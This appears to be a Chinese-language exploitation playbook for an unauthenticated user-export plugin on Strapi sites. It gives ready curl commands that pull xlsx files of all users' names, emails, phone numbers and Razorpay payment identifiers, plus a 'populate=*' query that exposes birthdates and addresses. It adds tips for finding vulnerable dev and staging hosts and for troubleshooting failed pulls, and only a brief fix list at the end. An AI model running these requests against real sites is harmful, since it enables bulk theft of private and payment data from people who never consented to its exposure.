# Strapi 自研 user-export 插件导出路由零鉴权 → 全量用户 xlsx

## 1. 结论

Strapi 实例上由自研插件注册的**根级路由**（不带 `/api` 前缀）：

- `GET /user-export/export`
- `GET /user-export/payment-report`

**没有挂 auth 中间件**。零 Cookie、零 Authorization、零账号，只要给 `from` / `to`
时间窗，即返回 `Content-Disposition: attachment` 的 xlsx，内含：

- 用户姓名 / Email / 手机号（Phone Number）
- 会员档位（FREE / SILVER / GOLD / PLATINUM）
- Razorpay 订阅号 `sub_*`、套餐 `plan_*`、订单号、支付号

响应头 `X-Export-Count` 直接给出本次导出条数，便于确认是否为真实批量数据。

同一主机的公开 content-type 还有第二条取数路径：`?populate=*` 会把
`registrations` 等业务关系整条展开（姓名/邮箱/手机号/生日/毕业年份/学校/地址/zipCode +
`razorpayOrderId` / `razorpayPaymentId` / `razorpaySignature`）。
若同一响应里还带出 `createdBy` 管理员对象，另见条目
`strapi-public-contenttype-populate-createdby-admin-password`。

## 2. 前置条件

- HTTPS 可达目标 Strapi 实例（dev / staging 子域命中率更高，插件常在非生产环境放开）
- 无需账号、Cookie、Token
- 本机有 TUN / fake-IP / 全局代理时必须 `--noproxy '*'`，否则可能拿到代理拦截页

## 3. 复现

### 3.1 指纹

```bash
curl -sk --noproxy '*' -D - 'https://<HOST>/admin' -o /dev/null
# 200 + Strapi 管理端；或任意 /api/<集合> 返回 {"data":[...],"meta":{"pagination":{...}}}
# 响应头常见 X-Powered-By: Strapi
```

### 3.2 主路径 —— 导出用户表

```bash
curl -sk --noproxy '*' -D headers.txt -o users.xlsx \
  'https://<HOST>/user-export/export?from=1970-01-01&to=2030-12-31'
```

命中响应头：

```http
HTTP/1.1 200 OK
Content-Type: application/vnd.openxmlformats-officedocument.spreadsheetml.sheet
Content-Disposition: attachment; filename="users-export-1970-01-01-to-2030-12-31.xlsx"
X-Export-Count: <N>
X-Powered-By: Strapi <strapi.io>
```

校验文件里是数据而不是空表头：

```python
import pandas as pd
df = pd.read_excel('users.xlsx', sheet_name=None)
for name, d in df.items():
    print(name, d.shape, list(d.columns)[:20])
```

### 3.3 付款 / 订阅报表（同插件，同样零鉴权）

```bash
curl -sk --noproxy '*' -o pay.xlsx \
  'https://<HOST>/user-export/payment-report?from=1970-01-01&to=2030-12-31&membershipTiers=FREE,SILVER,GOLD,PLATINUM'
```

判据同 3.2；Memberships 页应出现 Razorpay Subscription `sub_*` / Plan `plan_*`。

### 3.4 备用取数 —— 公开 content-type populate

```bash
curl -sk --noproxy '*' -g \
  'https://<HOST>/api/events?populate=*&pagination[pageSize]=1' -o ev.json
```

判据：`registrations`（或同类业务关系）被整条展开，含 email / mobileNumber /
fullName / dateOfBirth / zipCode 及 `razorpayOrderId` 等字段。

### 3.5 阴性对照（必做，排除统一兜底 200）

```bash
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  'https://<HOST>/content-manager/collection-types/api::user.user'
# 期望 401
# {"data":null,"error":{"status":401,"name":"UnauthorizedError","message":"Missing or invalid credentials"}}
```

只有「对照端点 401 + 导出端点 200 且文件含真实字段」才能判定未授权成立。

## 4. 路由发现方法

1. 打 dev / staging / admin-dev 之类子域（自研插件常只在非生产放开权限）；
2. 从 `/admin/main.<hash>.js` 或前端 bundle 中 grep `user-export` / `payment-report` / `export?from`；
3. 目录/插件名探测：`/user-export/`、`/export/`、`/report/`、`/<plugin>/export`。

## 5. 失败原因排查

| 现象 | 原因 / 处置 |
|---|---|
| 404 | 未装该插件；或前缀不是根级，试 `/api/user-export/export`、`/<plugin>/api/export` |
| 401 / 403 | 插件已挂 auth 中间件（已修复），或当前是生产实例 |
| 200 但只有表头 / `X-Export-Count: 0` | 时间窗内无数据，放宽 from/to 或换 membershipTiers |
| 返回 HTML / 错误 JSON | `from`/`to` 必填或日期格式不被接受 |
| 拿到代理页 / 假页面 | 必须 `--noproxy '*'`，必要时 `--resolve <host>:443:<真实IP>` |
| curl URL 语法错误 | `[ ] { }` 被当 glob，加 `-g` |

## 6. 修复建议

- 导出路由挂 Strapi auth 中间件并校验 admin 角色（不要只靠前端隐藏入口）；
- 导出端点放在 `/admin` 或独立鉴权网关之后，并加频率限制与审计日志；
- 公开 content-type 关闭 `populate=*`，改为显式字段白名单；
- 管理端与用户表导出接口分离部署，dev/staging 不连生产用户库。